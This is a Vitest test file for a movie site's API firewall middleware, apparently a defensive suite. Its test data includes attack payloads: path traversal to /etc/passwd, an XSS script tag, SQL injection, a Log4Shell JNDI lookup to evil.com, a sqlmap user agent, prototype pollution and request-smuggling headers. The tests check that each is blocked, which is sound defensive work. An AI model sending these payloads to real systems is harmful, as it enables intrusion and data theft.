import { describe, it, expect } from 'vitest';
import { applyApiSecurity } from '../lib/apiSecurity.js';

function createMockRes() {
  const headers = {};
  return {
    headers,
    statusCode: 200,
    body: null,
    ended: false,
    setHeader(k, v) { headers[k.toLowerCase()] = v; },
    removeHeader(k) { delete headers[k.toLowerCase()]; },
    status(code) {
      this.statusCode = code;
      return this;
    },
    json(payload) {
      this.body = payload;
      return this;
    },
    end() {
      this.ended = true;
      return this;
    }
  };
}

describe('WAF / API Security Firewall (lib/apiSecurity.js)', () => {
  it('allows trusted origins and sets strict security headers', () => {
    const res = createMockRes();
    const ok = applyApiSecurity(
      { method: 'GET', url: '/api/movies', headers: { origin: 'https://cinverse-six.vercel.app' }, query: {} },
      res
    );
    expect(ok).toBe(true);
    expect(res.headers['access-control-allow-origin']).toBe('https://cinverse-six.vercel.app');
    expect(res.headers['x-content-type-options']).toBe('nosniff');
    expect(res.headers['x-frame-options']).toBe('DENY');
    expect(res.headers['strict-transport-security']).toContain('max-age=63072000');
    expect(res.headers['content-security-policy']).toBe("default-src 'none'; frame-ancestors 'none'");
  });

  it('blocks untrusted CORS origins with 403', () => {
    const res = createMockRes();
    const ok = applyApiSecurity(
      { method: 'GET', url: '/api/movies', headers: { origin: 'https://evil-attacker.example' }, query: {} },
      res
    );
    expect(ok).toBe(false);
    expect(res.statusCode).toBe(403);
  });

  it('blocks double-encoded traversal, XSS, SQLi, and Log4Shell URLs with 400', () => {
    const payloads = [
      '/api/tmdb?path=%252e%252e%252fetc/passwd',
      '/api/omdb?t=%3Cscript%3Ealert(1)%3C/script%3E',
      '/api/trailer?title=test%20union%20select%201',
      '/api/movies?today=${jndi:ldap://evil.com/a}'
    ];
    for (const url of payloads) {
      const res = createMockRes();
      const ok = applyApiSecurity({ method: 'GET', url, headers: {}, query: {} }, res);
      expect(ok).toBe(false);
      expect(res.statusCode).toBe(400);
    }
  });

  it('blocks automated vulnerability scanners, TRACE methods, and prototype pollution', () => {
    const r1 = createMockRes();
    expect(applyApiSecurity({ method: 'GET', url: '/api/movies', headers: { 'user-agent': 'sqlmap/1.7' } }, r1)).toBe(false);
    expect(r1.statusCode).toBe(403);

    const r2 = createMockRes();
    expect(applyApiSecurity({ method: 'TRACE', url: '/api/movies', headers: {} }, r2)).toBe(false);
    expect(r2.statusCode).toBe(405);

    const r3 = createMockRes();
    expect(applyApiSecurity({ method: 'GET', url: '/api/movies', headers: {}, query: { ['__proto__']: 'polluted' } }, r3)).toBe(false);
    expect(r3.statusCode).toBe(400);
  });

  it('blocks HTTP smuggling headers and oversized payloads', () => {
    const r1 = createMockRes();
    expect(
      applyApiSecurity(
        { method: 'POST', url: '/api/feedback', headers: { 'transfer-encoding': 'chunked', 'content-length': '120' } },
        r1
      )
    ).toBe(false);
    expect(r1.statusCode).toBe(400);

    const r2 = createMockRes();
    expect(
      applyApiSecurity({ method: 'POST', url: '/api/feedback', headers: { 'content-length': '99999' } }, r2)
    ).toBe(false);
    expect(r2.statusCode).toBe(413);
  });
});